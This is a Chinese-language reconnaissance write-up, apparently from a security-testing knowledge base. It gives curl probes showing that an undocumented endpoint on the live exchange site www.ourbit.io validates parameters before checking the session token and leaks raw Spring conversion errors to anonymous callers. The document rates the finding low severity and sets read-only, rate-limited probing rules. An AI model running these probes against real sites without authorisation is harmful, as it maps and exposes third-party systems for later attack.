# Ourbit /api/customer/risk_material/detail：参数绑定层先于 uc-token 会话门 + Spring 类型转换异常匿名回显

## 适用面 / 指纹

- 目标：白标交易所主站（本例 `www.ourbit.io`），Spring 业务层，前置 openresty + Cloudflare。
- 本域存在**两个互不相通的前缀族**，别混：
  - `/api/platform/*` —— 资金/资产写面，见 kb#29111、kb#29135；
  - `/api/customer/*` —— 客服 / 风控材料域，**本条**。
- 响应信封：`{"code":<int>,"msg":"<text>","timestamp":<ms>}`（注意有的族不带 `_extend`）。
- 未注册路径统一落 **AmazonS3 + Next.js 404 壳**：`404 | 9232B | server: AmazonS3`，
  `md5=bb71ac70ad100f60242a21025ca8fae1`。这是本域最重要的阴性对照基线。

## 前置条件

- 零账号 / 零 Cookie / 零 Token / 零签名头。
- **必须 `curl --noproxy '*'` 直连**：该 vhost 对平台 mitmproxy 出口 TLS 断连，走代理 = 全假阴性。
- 固定头：`Accept: application/json` + `language: en-US`；UA 用桌面 Chrome（本例 Chrome/131）。
- 串行 ≥1.05s。

## 第 0 步：先做阴性对照（缺此步无法归因）

```bash
B='https://www.ourbit.io'
H=(-H 'Accept: application/json' -H 'language: en-US')

curl -sS --noproxy '*' "${H[@]}" "$B/api/customer/zzzQrandom143943x1/sub" \
  -o /dev/null -w '%{http_code}|%{size_download}|%{header_json}\n'
# → 404 | 9232B   md5=bb71ac70ad100f60242a21025ca8fae1（Next.js 404 壳，server: AmazonS3）

curl -sS --noproxy '*' "${H[@]}" "$B/api/customer/deposit_refund" -o /dev/null -w '%{http_code}|%{size_download}\n'
curl -sS --noproxy '*' "${H[@]}" "$B/api/customer/deposit_refund/zzzQrandom143943" -o /dev/null -w '%{http_code}|%{size_download}\n'
# → 均 404 | 9232B 同 md5
```

判读：该微服务**按精确完整路径注册**，组级裸前缀与随机段都落 404 壳。
因此后面拿到的任何 200 都是该端点自身实现，不是通配兜底 / SPA 兜底。

## 第 1 步：三态互斥 —— 参数层先于 uc-token 会话门（核心）

```bash
U="$B/api/customer/risk_material/detail"

curl -sS --noproxy '*' "${H[@]}" "$U" -w ' [%{http_code} %{size_download}B]\n'
# → 200 | 78B {"code":210510,"msg":"materialId can not be empty.","timestamp":...}

curl -sS --noproxy '*' "${H[@]}" "$U?materialId=" -w ' [%{http_code} %{size_download}B]\n'
# → 200 | 78B 同 materialId 文案（空串等同缺省）

curl -sS --noproxy '*' "${H[@]}" "$U?materialId=1" -w ' [%{http_code} %{size_download}B]\n'
# → 200 | 76B {"code":210510,"msg":"uc-token can not be empty.","timestamp":...}
```

**判据表**

| 入参 | HTTP | 字节 | msg | 含义 |
|---|---|---|---|---|
| 缺 `materialId` / `materialId=`（空串） | 200 | 78B | `materialId can not be empty.` | 参数必填层拒绝 |
| `materialId=<类型正确的数字>` | 200 | 76B | `uc-token can not be empty.` | 越过参数层，落会话门 |
| `materialId=<非数字串>` | 200 | 220B | Spring 转换异常原文 | 绑定层异常回显 |
| 未注册路径 | 404 | 9232B | Next.js 404 壳 | 非兜底基线 |
| `materialId[]=1` | 400 | 1549B | Tomcat 原生 Bad Request 页 | 容器级拒绝 |

两种 210510 文案互斥、逐字节可重复 ⇒ 必填校验 + 类型绑定发生在 uc-token 会话校验之前。
与同组其他端点（`risk_material/check_risk`、`risk_material/history`）恒回 `uc-token can not be empty.`
形成对照，方向相反。

## 第 2 步：框架类型转换异常原文回显（定性 info-leak 的依据）

```bash
curl -sS --noproxy '*' "${H[@]}" "$U?materialId=zzzQ143943" -w ' [%{http_code} %{size_download}B]\n'
```

```json
{"code":33333,
 "msg":"Failed to convert value of type 'java.lang.String' to required type 'java.lang.Long'; nested exception is java.lang.NumberFormatException: For input string: \"zzzQ143943\"",
 "timestamp":...}
```

→ `200 | 220B`。附 `memberId=68097313&uid=68097313` 不改变该层（同 220B、同 md5）。

匿名者可稳定获得：
1. 内部参数名 `materialId`；
2. 目标类型 `java.lang.Long`（强类型，不是 string）；
3. 异常类名 `java.lang.NumberFormatException` + Spring 转换器文案；
4. Jackson/Spring 错误包装口径（可用于后续构造精确 payload）。

## 第 3 步：载体探测（说明容器边界）

```bash
curl -sS --noproxy '*' "${H[@]}" "$U?materialId[]=1" -D - -o /dev/null
# → HTTP 400 | 1549B | Tomcat 原生 "HTTP Status 400 – Bad Request" 页
```

数组语法在这里被 **Tomcat/容器层**拒绝，不落到业务层 —— 说明该端点不是用数组语法枚举 DTO 的好载体
（对比 kb#29137 的 `/ucenter/api/mix_login_check`，那里数组语法才是判据）。

## 第 4 步：该端点不在前端契约中（增量性证据）

对 8 个已落盘前端形态（约 1500+ chunk）做 `grep -rhoE '"/api/customer/[^"]*'`，只命中 8 条字面量：

```
community_channel
deposit_refund/member_info
member_kyc_name
monitor/device_info/job?memberId=
monitor/device_info/submission
official_channel/getChannelNames
official_channel/verify?
risk_material/check_risk
```

`risk_material/detail` 与 `risk_material/history` **零命中** ⇒ 属服务端未公开端点。
这条同时推翻「`/api/customer` 路由表以这 8 条为界」的旧结论：应以服务端实测为准，不要用前端 chunk 闭合路由面。

## 影响边界（按此判读，别升级评级）

**已成立**
1. 服务端存在前端未引用的注册端点；
2. 参数校验层先于 uc-token 门，可零成本二分「参数层 / 会话层」（做探针很好用）；
3. 框架类型转换异常原文匿名回显（参数名 + `java.lang.Long` + `NumberFormatException`）。

**未成立**
1. 未取得 `code:0`、未取得 `data`、未回吐任何材料/KYC/风控数据；
2. 未取得 `Set-Cookie` 或 token；
3. 未写入任何数据；
4. `materialId` 类型补齐后回落统一 uc-token 门 ⇒ **不构成对象级 IDOR**
   （本轮无有效 uc-token，属「未验证」而非「阴性」，不要写成已排除）。

结论：**参数校验层前置 + 框架异常信息泄露**，severity=low。

## 失败 / 假阴性排查

| 现象 | 原因 |
|---|---|
| `curl: (35)` / TLS EOF / 空响应 | 走了 mitm 代理 → 加 `--noproxy '*'` |
| 所有路径都回 9232B 404 壳 | 打到了静态壳（路径写错 / 少了段）→ 回到第 0 步先用已知端点校准 |
| 缺参也回 `uc-token can not be empty.` | 该实例改了校验顺序，本判据不成立 |
| 非数字串回 400/500 而非 220B | 该实例加了统一异常包装，异常原文不外抛 |
| 随机路径也回 200|78B | 存在通配兜底，本判据不成立 |

## 证伪条件

- (a) 缺 `materialId` 与 `materialId=1` 返回同一响应 → 参数层前置不成立（实测 78B/76B 两种不同文案，方向相反）；
- (b) 随机路径也回 `200|78B` 或 `220B` → 是通配兜底（实测 `404|9232`，方向相反）；
- (c) 该端点能在公开 chunk 中找到引用 → 不构成未公开端点增量（实测 1500+ chunk 零命中，方向相反）。

## 复现纪律

只读 GET、单端点 ≤10 发、串行 ≥1.05s；不追 `materialId` 取值遍历、不尝试携带伪造 uc-token 刷量。
本类端点只用来「读框架结构」，不承载业务数据。